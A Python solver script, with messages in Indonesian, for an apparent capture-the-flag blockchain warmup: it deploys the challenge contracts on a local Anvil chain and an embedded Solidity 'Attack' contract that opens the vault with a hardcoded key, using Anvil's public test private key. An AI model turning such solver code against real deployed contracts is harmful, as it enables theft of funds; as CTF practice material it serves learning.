#!/usr/bin/env python3

import json
import sys
from pathlib import Path

from solcx import compile_standard, install_solc
from web3 import Web3


RPC_URL = "http://127.0.0.1:8545"

# Private key akun pertama Anvil.
PRIVATE_KEY = (
    "0xac0974bec39a17e36ba4a6b4d238ff944"
    "bacb478cbed5efcae784d7bf4f2ff80"
)

SOLC_VERSION = "0.8.20"

ATTACK_SOURCE = """
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

interface IWarmupVault {
    function open(bytes32 key) external;
}

contract Attack {
    constructor(address target) {
        bytes32 key = keccak256(
            abi.encodePacked("HIBCHB26 warmup")
        );

        IWarmupVault(target).open(key);
    }
}
"""


def load_sources(project_root: Path) -> dict:
    setup_path = project_root / "dist" / "Setup.sol"
    vault_path = project_root / "dist" / "Vault.sol"

    if not setup_path.exists():
        raise FileNotFoundError(f"File tidak ditemukan: {setup_path}")

    if not vault_path.exists():
        raise FileNotFoundError(f"File tidak ditemukan: {vault_path}")

    return {
        "dist/Setup.sol": {
            "content": setup_path.read_text(encoding="utf-8"),
        },
        "dist/Vault.sol": {
            "content": vault_path.read_text(encoding="utf-8"),
        },
        "solver/Attack.sol": {
            "content": ATTACK_SOURCE,
        },
    }


def compile_contracts(project_root: Path) -> dict:
    print(f"[*] Menggunakan solc {SOLC_VERSION}")
    install_solc(SOLC_VERSION)

    sources = load_sources(project_root)

    return compile_standard(
        {
            "language": "Solidity",
            "sources": sources,
            "settings": {
                "optimizer": {
                    "enabled": True,
                    "runs": 200,
                },
                "outputSelection": {
                    "*": {
                        "*": [
                            "abi",
                            "evm.bytecode.object",
                        ]
                    }
                },
            },
        },
        solc_version=SOLC_VERSION,
        allow_paths=str(project_root),
    )


def get_contract_artifact(
    compiled: dict,
    source_name: str,
    contract_name: str,
) -> tuple[list, str]:
    try:
        artifact = compiled["contracts"][source_name][contract_name]
        abi = artifact["abi"]
        bytecode = artifact["evm"]["bytecode"]["object"]
    except KeyError as error:
        available = json.dumps(
            compiled.get("contracts", {}),
            indent=2,
        )

        raise RuntimeError(
            f"Artifact {source_name}:{contract_name} tidak ditemukan.\n"
            f"Compiled contracts:\n{available}"
        ) from error

    if not bytecode:
        raise RuntimeError(
            f"Bytecode kosong untuk {source_name}:{contract_name}"
        )

    return abi, bytecode


def sign_and_send(
    web3: Web3,
    private_key: str,
    transaction: dict,
):
    account = web3.eth.account.from_key(private_key)
    signed = account.sign_transaction(transaction)

    raw_transaction = getattr(
        signed,
        "raw_transaction",
        None,
    )

    if raw_transaction is None:
        raw_transaction = getattr(
            signed,
            "rawTransaction",
            None,
        )

    if raw_transaction is None:
        raise RuntimeError(
            "Tidak dapat mengambil raw signed transaction"
        )

    tx_hash = web3.eth.send_raw_transaction(raw_transaction)
    receipt = web3.eth.wait_for_transaction_receipt(
        tx_hash,
        timeout=120,
    )

    if receipt.status != 1:
        raise RuntimeError(
            f"Transaction reverted: {tx_hash.hex()}"
        )

    return tx_hash, receipt


def deploy_contract(
    web3: Web3,
    private_key: str,
    abi: list,
    bytecode: str,
    constructor_args: tuple = (),
) -> str:
    account = web3.eth.account.from_key(private_key)

    contract = web3.eth.contract(
        abi=abi,
        bytecode=bytecode,
    )

    nonce = web3.eth.get_transaction_count(
        account.address,
        "pending",
    )

    constructor = contract.constructor(*constructor_args)

    estimated_gas = constructor.estimate_gas(
        {
            "from": account.address,
        }
    )

    transaction = constructor.build_transaction(
        {
            "from": account.address,
            "nonce": nonce,
            "chainId": web3.eth.chain_id,
            "gas": int(estimated_gas * 1.3),
            "gasPrice": web3.eth.gas_price,
        }
    )

    tx_hash, receipt = sign_and_send(
        web3,
        private_key,
        transaction,
    )

    if not receipt.contractAddress:
        raise RuntimeError(
            "Deployment tidak menghasilkan alamat kontrak"
        )

    address = Web3.to_checksum_address(
        receipt.contractAddress
    )

    print(f"[+] Transaction : {tx_hash.hex()}")
    print(f"[+] Deployed    : {address}")

    return address


def main() -> None:
    # solve.py berada di project_root/solver/solve.py
    project_root = Path(__file__).resolve().parent.parent

    web3 = Web3(
        Web3.HTTPProvider(
            RPC_URL,
            request_kwargs={"timeout": 30},
        )
    )

    if not web3.is_connected():
        raise RuntimeError(
            f"Tidak dapat terhubung ke Anvil di {RPC_URL}"
        )

    account = web3.eth.account.from_key(PRIVATE_KEY)

    print(f"[+] RPC        : {RPC_URL}")
    print(f"[+] Chain ID   : {web3.eth.chain_id}")
    print(f"[+] Player     : {account.address}")
    print(
        f"[+] Balance    : "
        f"{web3.from_wei(web3.eth.get_balance(account.address), 'ether')} ETH"
    )

    compiled = compile_contracts(project_root)

    setup_abi, setup_bytecode = get_contract_artifact(
        compiled,
        "dist/Setup.sol",
        "Setup",
    )

    vault_abi, _ = get_contract_artifact(
        compiled,
        "dist/Vault.sol",
        "WarmupVault",
    )

    attack_abi, attack_bytecode = get_contract_artifact(
        compiled,
        "solver/Attack.sol",
        "Attack",
    )

    print("\n[*] Deploying Setup...")

    setup_address = deploy_contract(
        web3,
        PRIVATE_KEY,
        setup_abi,
        setup_bytecode,
    )

    setup = web3.eth.contract(
        address=setup_address,
        abi=setup_abi,
    )

    target_address = Web3.to_checksum_address(
        setup.functions.TARGET().call()
    )

    print(f"[+] Setup      : {setup_address}")
    print(f"[+] Target     : {target_address}")
    print(f"[+] Solved awal: {setup.functions.isSolved().call()}")

    print("\n[*] Deploying Attack...")

    attack_address = deploy_contract(
        web3,
        PRIVATE_KEY,
        attack_abi,
        attack_bytecode,
        (target_address,),
    )

    vault = web3.eth.contract(
        address=target_address,
        abi=vault_abi,
    )

    opened = vault.functions.opened().call()
    solver = vault.functions.solver().call()
    solved = setup.functions.isSolved().call()

    print("\n========== RESULT ==========")
    print(f"[+] Attack     : {attack_address}")
    print(f"[+] Opened     : {opened}")
    print(f"[+] Solver     : {solver}")
    print(f"[+] isSolved   : {solved}")

    if not solved:
        raise RuntimeError(
            "Exploit gagal: challenge belum solved"
        )

    if solver.lower() != account.address.lower():
        raise RuntimeError(
            "Solver address tidak sama dengan player"
        )

    print("[+] HIBCHB26 blockchain warmup solved")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[-] Dihentikan")
        sys.exit(130)
    except Exception as error:
        print(f"\n[-] Error: {error}", file=sys.stderr)
        sys.exit(1)